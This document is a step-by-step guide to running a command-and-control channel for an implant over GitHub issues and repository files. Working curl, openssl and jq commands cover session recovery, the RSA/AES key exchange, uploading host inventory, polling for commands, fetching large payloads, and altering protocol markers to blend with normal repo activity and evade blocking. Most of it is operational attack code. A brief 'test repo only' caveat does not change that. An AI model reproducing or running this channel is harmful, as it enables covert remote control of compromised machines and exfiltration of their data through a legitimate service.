# GitHub Issues and Repository Files as a C2 Channel

## Preconditions, scopes, and prerequisites

| Item | Requirement | Notes |
|---|---|---|
| Account | GitHub account with access to the target repository | Test repo only unless explicitly authorized |
| Token (fine-grained) | Issues: **read & write**; Contents: **read & write** | Scoped to the single repository |
| Token (classic) | `repo` scope | Broad — prefer fine-grained |
| Transport | Outbound HTTPS to `api.github.com` from host | 443/tcp |
| Media type | `application/vnd.github+json` for REST calls | `application/vnd.github.raw` for >1 MB reads |
| Host ID | Short hexadecimal identifier per host | Protocol marker, not an API requirement |
| Issue state | Must read **both** `state=open` and `state=closed` | Sessions persist across closure |
| Keys | Server RSA public key (from repo file); fresh 16-byte session key per host | Session key never reused across hosts |

Anyone holding a sufficiently privileged token can read the same channel — treat the PAT as a C2 credential, rotate it as one.

## Technique: Recover prior session state from issues

**When to use:** On implant startup, to re-establish a session that a previous beacon already opened, before creating any new state.

1. Query open issues and read each issue title for the host ID marker and the body for the handshake state.
2. Query closed issues with the same parsing — a prior session may have been closed by an operator or a script.
3. Match an issue whose title encodes this host's ID (`1[ID]` form) and whose body encodes the current state (`hel` = handshake started, `hey` = session live).
4. If a matching issue is found, resume from its recorded state instead of creating a duplicate.
5. If none exists, proceed to session creation.

```
base="https://api.github.com/repos/$OWNER/$REPO"
curl -fsS -H "Authorization: Bearer $GH_TOKEN" -H 'Accept: application/vnd.github+json' \
  "$base/issues?state=open"
curl -fsS -H "Authorization: Bearer $GH_TOKEN" -H 'Accept: application/vnd.github+json' \
  "$base/issues?state=closed"
```

## Technique: Open the session issue

**When to use:** Immediately after state recovery finds no live session for this host ID.

1. Compute the host ID as a short hexadecimal string.
2. Create an **open** issue titled `1[ID]` with body `hel` — `hel` means "handshake initiated, awaiting server".
3. Store the returned `issue_number` as the session handle for all later `PATCH` calls.
4. Keep the issue open for the life of the session; only the body changes as the state machine advances.

```
base="https://api.github.com/repos/$OWNER/$REPO"
issue_number=$(curl -fsS -X POST -H "Authorization: Bearer $GH_TOKEN" -H 'Accept: application/vnd.github+json' \
"$base/issues" -d '{"title":"11000","body":"hel"}' | jq -r .number)
```

## Technique: Exchange the server public key

**When to use:** After the issue exists, before any symmetric traffic.

1. Read a repository file whose name starts with `2[ID]` — this is the server's RSA public key.
2. Fetch it through the Contents API. For files ≤ 1 MB the JSON response carries Base64 `content`; decode it.
3. Parse the PEM key and validate it loads before using it.
4. Treat the `2` prefix as "server-to-host" for the rest of the session.

```
base="https://api.github.com/repos/$OWNER/$REPO"
curl -fsS -H "Authorization: Bearer $GH_TOKEN" -H 'Accept: application/vnd.github+json' \
  "$base/contents/2$HOST_ID" | jq -r .content | base64 -d > server_pub.pem
```

## Technique: Establish the per-host session key

**When to use:** Once the RSA public key is validated; this key protects every subsequent payload.

1. Generate a fresh 16-byte session key — never reuse across hosts or sessions.
2. RSA-encrypt the session key with the server's public key.
3. Base64-encode the ciphertext and upload it as a file prefixed `1[ID]` (host-to-server).
4. Do not write the plaintext key, the PAT, or the ciphertext into the issue body or any committed file.

```
key=$(openssl rand -base64 16 | tr '+/' '-_' | tr -d '=')
openssl pkeyutl -encrypt -pubin -inkey server_pub.pem -pkeyopt rsa_padding_mode:pkcs1 \
  -in <(printf '%s' "$key" | xxd -r -p) -out session.enc
b64=$(base64 -w0 session.enc)
sha=$(curl -fsS -H "Authorization: Bearer $GH_TOKEN" -H 'Accept: application/vnd.github+json' \
  "$base/contents/1$HOST_ID" | jq -r '.sha // empty')
```

## Technique: Upload or replace a repository file

**When to use:** Any time the host writes a `1[ID]`-prefixed file (session key blob, host inventory, command output).

1. Build the JSON body: `message`, `content` (Base64 of the file bytes), and `branch`.
2. If the file already exists, include its current blob `sha` in the body — omitting it rejects the write.
3. `PUT` the file to the Contents path; the response returns the new blob `sha`.
4. Keep the Base64 payload free of shell-interpretable characters until you have encoded it — do not hand-assemble.

```
printf '{"message":"host beacon","content":"%s","branch":"%s"}' "$b64" "$BRANCH" > body.json
[ -n "$sha" ] && jq --arg s "$sha" '.+{sha:$s}' body.json > body2.json || cp body.json body2.json
curl -fsS -X PUT -H "Authorization: Bearer $GH_TOKEN" -H 'Accept: application/vnd.github+json' \
  "$base/contents/1$HOST_ID" -d @body2.json | jq -r '.content.sha'
```

## Technique: Derive the transport IV and per-file keys

**When to use:** Before encrypting or decrypting any exchanged file, on both directions.

1. Take the IV embedded in the server-supplied `2[ID]` file and XOR it byte-wise with the 16-byte session key. The result is the IV for the session's file traffic.
2. Read the key material out of **each filename**: the filename's own random 16-byte component is the per-file key.
3. Encrypt with AES using the derived IV and the per-file key for outbound (`1[ID]`) files; decrypt inbound (`2[ID]`) files with the same scheme.
4. Because the per-file key lives in the filename, the filename carries both routing and key material — a leaked filename exposes exactly one file.

```
iv=$(python3 -c "import os,sys;k=bytes.fromhex(sys.argv[1]);e=bytes.fromhex(sys.argv[2]);print((bytes(a^b for a,b in zip(e,k))).hex())" "$SESSION_KEY_HEX" "$EMBEDDED_IV_HEX")
openssl enc -aes-256-cbc -K "$FILEKEY_HEX" -iv "$iv" -in plaintext -out payload.enc
```

## Technique: Verify the server challenge before transmitting

**When to use:** After the session key is uploaded, to prove the server holds the matching private key and that the channel is live.

1. Read the next `2`-prefixed file (server-to-host).
2. Decrypt it with the derived IV and the filename's per-file key.
3. Require the plaintext to equal `hel` exactly. Anything else — garbage, another host's data, a stale file — aborts the session.
4. Only after the challenge passes, upload any host data.

## Technique: Report host information and advance the state machine

**When to use:** After the challenge decrypts to `hel`.

1. Collect host information (hostname, user, OS, network interfaces, agent version) and encrypt it with the session IV plus the per-file key of the outbound file.
2. Upload it as a `1[ID]`-prefixed file.
3. `PATCH` the issue body from `hel` to `hey` — `hey` means "host registered, poll for commands".
4. Only now begin command polling; polling before the body flips causes the server to treat the host as still handshaking.

```
base="https://api.github.com/repos/$OWNER/$REPO"
curl -fsS -X PATCH -H "Authorization: Bearer $GH_TOKEN" -H 'Accept: application/vnd.github+json' \
"$base/issues/$issue_number" -d '{"body":"hey"}'
```

## Technique: Poll for commands

**When to use:** Continuously, once the issue body reads `hey`.

1. Poll for new `2[ID]`-prefixed files at a fixed interval with jitter.
2. Decrypt each with the derived IV and its own filename key.
3. Track consumed files so a poll does not re-execute an old command — the filename's random component doubles as a unique command identifier; persist processed identifiers locally.
4. Write results back as new `1[ID]`-prefixed files and leave the issue body at `hey`.
5. Expire and remove stale inbound files once acknowledged, so the queue does not grow.

## Technique: Read files above 1 MB

**When to use:** When payload or output exceeds the Base64-JSON response limit.

| File size | Retrieval method |
|---|---|
| ≤ 1 MB | `GET /contents/{path}` with `Accept: application/vnd.github+json`, decode `.content` |
| 1–100 MB | `GET /contents/{path}` with `Accept: application/vnd.github.raw` |
| > 100 MB | Blob via Git database endpoints; raw download URL only if `download_url` is present |

```
curl -fsSL -H "Authorization: Bearer $GH_TOKEN" \
  -H 'Accept: application/vnd.github.raw' \
  "$base/contents/2$HOST_ID" -o payload.bin
```

## Technique: Keep credentials out of artifacts

**When to use:** At every step that touches the PAT — never after the fact.

1. Read the token from the environment (`GH_TOKEN`); never place it in the URL, query string, issue body, file content, or a committed path.
2. Never `git push` the PAT to the repository the channel uses — the token and the channel live in the same trust domain, so a repo reader gets both.
3. Use a dedicated fine-grained token limited to one repository, with only Issues (read/write) and Contents (read/write).
4. Rotate the token on a schedule and on operator command; rotation must be accompanied by re-handshaking because the server authenticates the token on each API call.
5. Check the audit log (`GET /repos/{owner}/{repo}/activity` and organization audit endpoints) for token use after any suspected exposure.

## Technique: Adapt the protocol rather than cloning it

**When to use:** When the observed markers (`hel`/`hey`, `1`/`2` prefixes, the exact ID range) are blocked or need to blend with normal repo activity.

1. Preserve the two-part split: mutable per-host state in one channel, encrypted payload objects in the other.
2. Preserve the binding: both the state record and every object key to the same host ID, so a host only accepts its own traffic.
3. Change freely: issue title/body markers, prefix digits, ID range, cipher suite, and file naming convention — none are GitHub requirements.
4. Keep the invariants that matter: the server's key file arrives first, the host proves key possession before sending data, the state record advances only after a successful round-trip, and each file carries its own key.
5. Test the modified protocol against a scratch repository with a scoped test PAT before field use; verify open/closed issue recovery, file replacement with SHA, and the raw-media path for large payloads.
